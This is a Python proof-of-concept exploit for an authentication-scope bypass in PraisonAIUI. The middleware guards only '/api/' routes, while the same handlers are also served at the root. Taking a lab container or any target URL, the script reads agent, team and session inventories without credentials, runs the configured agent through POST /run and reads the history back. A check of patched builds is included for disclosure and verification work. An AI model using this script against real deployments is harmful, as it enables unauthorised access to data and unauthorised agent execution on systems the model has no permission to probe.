#!/usr/bin/env python3
"""CVE-2026-140348 -- PraisonAIUI `AuthEnforcementMiddleware` gates a path prefix,
not the handlers.

`AuthEnforcementMiddleware.__call__` enforces a Bearer token only when
`scope["path"].startswith("/api/")`. `create_app()` registers the same handler
functions twice, once under that prefix and once at the root:

    Route("/agents",   list_agents)      Route("/api/agents",   list_agents)
    Route("/sessions", list_sessions)    Route("/api/sessions", list_sessions)
    Route("/run",      run_agent)        -- no /api/ copy
    Route("/teams",    list_teams)       Route("/api/teams",    list_teams)

So a deployment that sets `AUTH_ENFORCE=true` -- which the project's own
`docs/features/deployment.md:229` names as the control for public exposure --
closes the `/api/` copies and leaves the unprefixed copies open. The middleware
is active and verifies tokens correctly; it is never consulted for the second
mount.

The bug has no injection payload. The payload is the request: a credential-free
`POST /run` whose body carries a unique marker. The marker comes back inside the
model's reply, which is what separates "the handler answered" from "the
configured agent executed".

    python3 poc.py --start --expect vulnerable   # boot the lab, verify it
    python3 poc.py -u http://host:port --expect vulnerable
    python3 poc.py -u http://host:port --expect patched

Exit codes: 0 verified, 1 not vulnerable, 2 inconclusive.

The control matrix is the point, not the last row alone. Five cases separate
"the prefix check is the defect" from weaker explanations:

    GET  /api/sessions   no credential   -> 401   middleware active
    GET  /api/sessions   bogus Bearer    -> 401   tokens are actually verified
    GET  /sessions       no credential   -> 200   the bypass
    GET  /sessions       bogus Bearer    -> 200   middleware not consulted at all
    POST /run            no credential   -> 200   agent executed, marker echoed

A patched build (aiui>=0.3.155) turns the last three into 401 while the first two
stay 401, so `--expect patched` asserts the same rows with opposite outcomes.
That is what makes the differential real rather than a version string.
"""

from __future__ import annotations

import argparse
import json
import re
import secrets
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

CVE = "CVE-2026-140348"
IMAGE = "praisonaiui:0.3.154"
CONTAINER_PORT = 8082

#: Prefix the in-image stub model puts on every reply. Requiring it is what
#: makes the execution row meaningful: the provider has a fallback that repeats
#: the attacker's string without calling a model at all, and a PoC that accepted
#: the bare marker would pass on that fallback and prove nothing.
LLM_PREFIX = "LAB-LLM-REPLY:"

TIMEOUT = 60
RUN_TIMEOUT = 240   # first /run in a fresh process pays model-client init


# --------------------------------------------------------------------------
# transport
# --------------------------------------------------------------------------

def _req(url, method="GET", headers=None, body=None, timeout=TIMEOUT):
    """Return (status, body). Transport failure is status 0, never an exception."""
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, method=method)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:            # noqa: BLE001 - transport failure is data here
        return 0, str(e)


def sse_collect(text):
    """Return the joined content of an SSE body, or '' if it is not SSE."""
    content = []
    for line in text.splitlines():
        if not line.startswith("data: "):
            continue
        try:
            ev = json.loads(line[6:])
        except json.JSONDecodeError:
            continue
        t = ev.get("type")
        if t == "run_content":
            content.append(ev.get("token") or ev.get("content") or "")
        elif t == "run_completed" and ev.get("content"):
            content = [ev["content"]]
        elif t == "run_error":
            content.append(f"<run_error: {ev.get('error')}>")
    return "".join(content)


# --------------------------------------------------------------------------
# lab bring-up (only when --start; the PoC itself uses HTTP alone)
# --------------------------------------------------------------------------

def start_lab(image=IMAGE, name="cve-2026-140348"):
    subprocess.run(["docker", "rm", "-f", name], capture_output=True)
    r = subprocess.run(["docker", "run", "-itdP", "--name", name, image],
                       capture_output=True, text=True)
    if r.returncode != 0:
        sys.exit(f"docker run failed: {r.stderr.strip()}")
    deadline = time.time() + 180
    while time.time() < deadline:
        st = subprocess.run(
            ["docker", "inspect", "--format", "{{.State.Health.Status}}", name],
            capture_output=True, text=True).stdout.strip()
        if st == "healthy":
            break
        if st == "unhealthy":
            sys.exit(f"{name} reported unhealthy; see `docker logs {name}`")
        time.sleep(2)
    else:
        sys.exit(f"{name} did not become healthy in 180s")
    out = subprocess.run(["docker", "port", name, f"{CONTAINER_PORT}/tcp"],
                         capture_output=True, text=True).stdout.strip()
    if not out:
        sys.exit(f"{name} publishes no {CONTAINER_PORT}/tcp")
    host, port = out.rsplit(":", 1)
    return name, f"http://{'127.0.0.1' if host in ('', '0.0.0.0', '::') else host}:{port}"


# --------------------------------------------------------------------------
# the run
# --------------------------------------------------------------------------

class Report:
    def __init__(self, base):
        self.base = base
        self.rows = []

    def add(self, name, ok, observed, expected):
        self.rows.append((name, ok, observed, expected))
        return ok

    def show(self, title):
        print(f"\n{title}")
        w = max(len(n) for n, _, _, _ in self.rows) + 2
        ow = max(len(o) for _, _, o, _ in self.rows) + 2
        ew = max(len(e) for _, _, _, e in self.rows) + 2
        print(f"  {'request'.ljust(w)}{'observed'.ljust(ow)}{'expected'.ljust(ew)}verdict")
        print("  " + "-" * (w + ow + ew + 8))
        for n, ok, o, e in self.rows:
            print(f"  {n.ljust(w)}{o.ljust(ow)}{e.ljust(ew)}{'OK' if ok else 'MISMATCH'}")
        return all(ok for _, ok, _, _ in self.rows)


def run_checks(base_addr, expect):
    """Drive the matrix. Returns (Report, headline_ok, headline)."""
    base = base_addr.rstrip("/")
    rep = Report(base)
    marker = "CVE-2026-140348-" + secrets.token_hex(4).upper()

    vuln = expect == "vulnerable"
    # What each unprefixed route is required to answer, per build.
    want_open = 200 if vuln else 401

    print(f"target : {base}")
    print(f"expect : {expect}")
    print(f"marker : {marker}")

    # ---- the prefix check itself: identical on both builds ----------------
    s, _ = _req(f"{base}/api/sessions")
    rep.add("control  GET /api/sessions (no credential)", s == 401,
            f"HTTP {s}", "HTTP 401")
    s, _ = _req(f"{base}/api/sessions", headers={"Authorization": "Bearer bogus-token"})
    rep.add("control  GET /api/sessions (bogus token)", s == 401,
            f"HTTP {s}", "HTTP 401")

    # ---- the unprefixed mount of the same handler -------------------------
    s, body = _req(f"{base}/sessions")
    rep.add("bypass   GET /sessions (no credential)", s == want_open,
            f"HTTP {s}", f"HTTP {want_open}")
    s, _ = _req(f"{base}/sessions", headers={"Authorization": "Bearer bogus-token"})
    rep.add("bypass   GET /sessions (bogus token)", s == want_open,
            f"HTTP {s}", f"HTTP {want_open}")

    # ---- disclosure -------------------------------------------------------
    s, body = _req(f"{base}/agents")
    try:
        agents = json.loads(body).get("agents", []) if s == 200 else []
    except json.JSONDecodeError:
        agents = []
    if vuln:
        # The lab registers exactly one agent; reading the inventory without a
        # credential is the disclosure, so an empty list is a failed row.
        rep.add("disclose GET /agents (no credential)",
                s == 200 and bool(agents),
                f"HTTP {s}, {len(agents)} agent(s)", "HTTP 200, >=1 agent")
    else:
        rep.add("disclose GET /agents (no credential)", s == 401,
                f"HTTP {s}", "HTTP 401")
    agent_id = agents[0].get("agent_id", "researcher") if agents else "researcher"

    s, _ = _req(f"{base}/teams")
    rep.add("disclose GET /teams (no credential)", s == want_open,
            f"HTTP {s}", f"HTTP {want_open}")

    # ---- execution --------------------------------------------------------
    s, body = _req(f"{base}/sessions", method="POST",
                   headers={"content-type": "application/json"}, body="{}")
    try:
        session_id = json.loads(body).get("session_id", "") if s == 200 else ""
    except json.JSONDecodeError:
        session_id = ""
    rep.add("execute  POST /sessions (no credential)",
            (s == 200 and bool(session_id)) if vuln else s == 401,
            f"HTTP {s}" + (f", {session_id[:8]}..." if session_id else ""),
            "HTTP 200 + session id" if vuln else "HTTP 401")

    payload = json.dumps({"session_id": session_id, "agent": agent_id, "message": marker})
    s, body = _req(f"{base}/run", method="POST",
                   headers={"content-type": "application/json"}, body=payload,
                   timeout=RUN_TIMEOUT)
    reply = sse_collect(body) if s == 200 else ""
    if vuln:
        # Both conditions: the marker proves the attacker's input reached the
        # model, the prefix proves a model was called at all.
        ran = s == 200 and marker in reply and LLM_PREFIX in reply
        rep.add("execute  POST /run (no credential)", ran,
                f"HTTP {s}, {reply[:40]!r}" if reply else f"HTTP {s}",
                f"HTTP 200, {LLM_PREFIX} + marker")
    else:
        rep.add("execute  POST /run (no credential)", s == 401,
                f"HTTP {s}, {reply[:40]!r}" if reply else f"HTTP {s}", "HTTP 401")

    # ---- history read-back ------------------------------------------------
    if session_id:
        s, body = _req(f"{base}/sessions/{session_id}/runs")
        if vuln:
            rep.add("readback GET /sessions/{id}/runs", s == 200 and marker in body,
                    f"HTTP {s}, {'marker present' if marker in body else 'marker absent'}",
                    "HTTP 200, marker present")
        else:
            rep.add("readback GET /sessions/{id}/runs", s == 401, f"HTTP {s}", "HTTP 401")

    # The reachability guard: every row failing with transport error 0 means the
    # target never answered, which is not evidence of a patched build.
    observed = [o for _, _, o, _ in rep.rows]
    if all(o.startswith("HTTP 0") for o in observed):
        return rep, None, "no HTTP response from any probed route"

    ok = all(r[1] for r in rep.rows)
    if vuln:
        headline = ("an unauthenticated client read the deployment's state and executed its "
                    "configured agent through the unprefixed routes, while the /api/ copies "
                    "of the same handlers returned 401")
    else:
        headline = ("every unprefixed handler refuses an unauthenticated request; the two "
                    "/api/ controls still return 401, so the guard is active and its scope "
                    "is now the whole application")
    return rep, ok, headline


def main():
    ap = argparse.ArgumentParser(
        description=f"{CVE}: PraisonAIUI auth scope bypass",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("-u", "--target", default=None,
                    help="base URL of a running deployment (default: $TARGET)")
    ap.add_argument("--start", action="store_true",
                    help=f"boot the lab with `docker run -itdP {IMAGE}` and use it")
    ap.add_argument("--image", default=IMAGE, help=f"image for --start (default {IMAGE})")
    ap.add_argument("--expect", choices=["vulnerable", "patched"], default=None,
                    help="required behaviour; exits 1 when the observation disagrees")
    ap.add_argument("--json", default=None, metavar="FILE",
                    help="write the rows as JSON for a report to quote")
    args = ap.parse_args()

    import os
    target = args.target or os.environ.get("TARGET")
    container = None
    if args.start or not target:
        container, target = start_lab(args.image)
    if not args.expect:
        # Without --expect the script still reports, but the exit code cannot
        # assert a specific build -- say so rather than guessing "vulnerable".
        print("note: no --expect given; reporting only, exit code reflects the "
              "vulnerable-build outcome\n")
        args.expect = "vulnerable"

    rep, ok, headline = run_checks(target, args.expect)
    rep.show(f"{args.expect}")

    verdict = "INCONCLUSIVE" if ok is None else ("CONFIRMED" if ok else "MISMATCH")
    print(f"\nHEADLINE: {verdict} -- {headline}")
    if ok is None:
        print("Nothing was measured: the target did not answer any probed route.")
        code = 2
    elif ok:
        code = 0
    else:
        print(f"Expected the {args.expect} behaviour and did not observe it.")
        code = 1

    if args.json:
        with open(args.json, "w") as f:
            json.dump({"cve": CVE, "target": target, "expect": args.expect,
                       "verdict": verdict, "headline": headline,
                       "rows": [{"request": n, "ok": o, "observed": ob, "expected": ex}
                                for n, o, ob, ex in rep.rows]}, f, indent=2)
        print(f"wrote {args.json}")

    if container:
        print(f"\nlab container {container} left running; docker rm -f {container} to remove")
    return code


if __name__ == "__main__":
    sys.exit(main())
